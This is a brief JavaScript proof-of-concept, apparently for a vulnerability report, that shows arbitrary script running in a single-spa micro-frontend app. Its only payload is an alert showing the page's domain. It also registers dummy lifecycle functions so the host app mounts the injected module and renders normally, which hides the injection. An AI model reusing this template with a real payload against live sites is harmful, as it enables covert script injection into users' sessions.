/* Minimal PoC. Serve as:
 *   Content-Type: application/javascript
 *   Access-Control-Allow-Origin: *
 */
alert("XSS - arbitrary JS executing in " + document.domain + "\norigin: " + location.origin);

/* Keep this: registers valid single-spa lifecycles so the SPA mounts this as the real
 * micro-frontend and the page renders normally behind the alert. Without it the import
 * rejects and the app shows an error screen, which weakens the screenshot. */
if (typeof System !== "undefined" && System.register) {
  System.register([], function (exp) {
    return { execute: function () {
      exp("bootstrap", function () { return Promise.resolve(); });
      exp("mount",     function () { return Promise.resolve(); });
      exp("unmount",   function () { return Promise.resolve(); });
    }};
  });
}
